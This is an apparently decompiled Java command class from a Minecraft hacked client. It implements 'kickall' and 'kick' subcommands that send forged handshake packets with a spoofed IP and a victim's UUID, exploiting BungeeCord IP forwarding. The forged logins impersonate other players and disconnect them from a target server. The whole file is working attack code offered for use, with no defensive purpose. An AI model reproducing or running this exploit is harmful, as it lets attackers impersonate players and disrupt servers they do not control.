package me.remix.command;

import java.net.InetAddress;
import java.util.Random;
import net.minecraft.client.gui.GuiIngameMenu;
import net.minecraft.client.gui.GuiPlayerTabOverlay;
import net.minecraft.client.network.NetHandlerLoginClient;
import net.minecraft.client.network.NetHandlerPlayClient;
import net.minecraft.client.network.NetworkPlayerInfo;
import net.minecraft.network.EnumConnectionState;
import net.minecraft.network.NetworkManager;
import net.minecraft.network.handshake.client.C00Handshake;
import net.minecraft.network.login.client.C00PacketLoginStart;

public final class KickAllCommand extends AbstractCommand {
   private String targetServerAddress;

   private Boolean setTargetServer(String[] arr) {
      this.targetServerAddress = arr[2];
      CommandManager.logError("Target server IP set to: " + arr[2]);
      return true;
   }

   private void kickAllAtAddress(String string) {
      try {
         Random var3 = new Random();
         int var4 = Integer.parseInt(string.split(":")[1]);
         NetHandlerPlayClient var5 = mc.thePlayer.sendQueue;

         for (Object _obj_30 : GuiPlayerTabOverlay.field_175252_a.sortedCopy(var5.getPlayerInfoMap())) {
            NetworkPlayerInfo var8 = (NetworkPlayerInfo)_obj_30;
            if (!var8.getGameProfile().getName().equalsIgnoreCase(mc.thePlayer.getName())) {
               InetAddress var9 = InetAddress.getByName(string.split(":")[0]);

               for (int var10 = 0; var10 < 5; var10++) {
                  NetworkManager var11 = NetworkManager.func_181124_a(var9, var4, true);
                  var11.setNetHandler(new NetHandlerLoginClient(var11, mc, new GuiIngameMenu()));
                  var11.sendPacket(
                     new C00Handshake(
                        47,
                        string.split(":")[0]
                           + "\u000032.123."
                           + var3.nextInt(255)
                           + "."
                           + var3.nextInt(255)
                           + "\u0000"
                           + var8.getGameProfile().getId().toString(),
                        var4,
                        EnumConnectionState.LOGIN
                     )
                  );
                  var11.sendPacket(new C00PacketLoginStart(var8.getGameProfile()));
               }
            }
         }

         CommandManager.logError("Kicked all!");
      } catch (Exception var12) {
         CommandManager.logError(this.getCommandName());
      }
   }

   private void kickPlayerByName(String string) {
      try {
         Random var3 = new Random();
         NetHandlerPlayClient var4 = mc.thePlayer.sendQueue;

         for (Object _obj_67 : GuiPlayerTabOverlay.field_175252_a.sortedCopy(var4.getPlayerInfoMap())) {
            NetworkPlayerInfo var7 = (NetworkPlayerInfo)_obj_67;
            if (var7.getGameProfile().getName().equalsIgnoreCase(string)) {
               int var8 = Integer.parseInt(this.targetServerAddress.split(":")[1]);
               InetAddress var9 = InetAddress.getByName(this.targetServerAddress.split(":")[0]);

               for (int var10 = 0; var10 < 5; var10++) {
                  NetworkManager var11 = NetworkManager.func_181124_a(var9, var8, true);
                  var11.setNetHandler(new NetHandlerLoginClient(var11, mc, new GuiIngameMenu()));
                  var11.sendPacket(
                     new C00Handshake(
                        47,
                        string.split(":")[0]
                           + "\u000032.123."
                           + var3.nextInt(255)
                           + "."
                           + var3.nextInt(255)
                           + "\u0000"
                           + var7.getGameProfile().getId().toString(),
                        var8,
                        EnumConnectionState.LOGIN
                     )
                  );
                  var11.sendPacket(new C00PacketLoginStart(var7.getGameProfile()));
               }

               CommandManager.logError("Kicked " + var7.getGameProfile().getName() + ".");
            }
         }
      } catch (Exception var12) {
         CommandManager.logError(this.getCommandName());
      }
   }

   private Boolean executeKick(String[] arr) {
      String var2 = arr[2];
      new Thread(() -> this.kickPlayerByName(var2)).start();
      return true;
   }

   public KickAllCommand() {
      super("Kickall", new String[]{"kickall", "kick"});
      this.registerSubcommand("setkick", 3, new String[]{"setkick", "st"}, this::setTargetServer);
      this.registerSubcommand("kickall", 3, new String[]{"kickall", "ka"}, this::kickAllPlayers);
      this.registerSubcommand("kick", 3, new String[]{"kick", "k"}, this::executeKick);
   }

   @Override
   public String getCommandName() {
      return "kickall <setkick/kickall/kick> <ip:port/nick>";
   }

   private Boolean kickAllPlayers(String[] arr) {
      String var2 = arr[2];
      new Thread(() -> this.kickAllAtAddress(var2)).start();
      return true;
   }
}
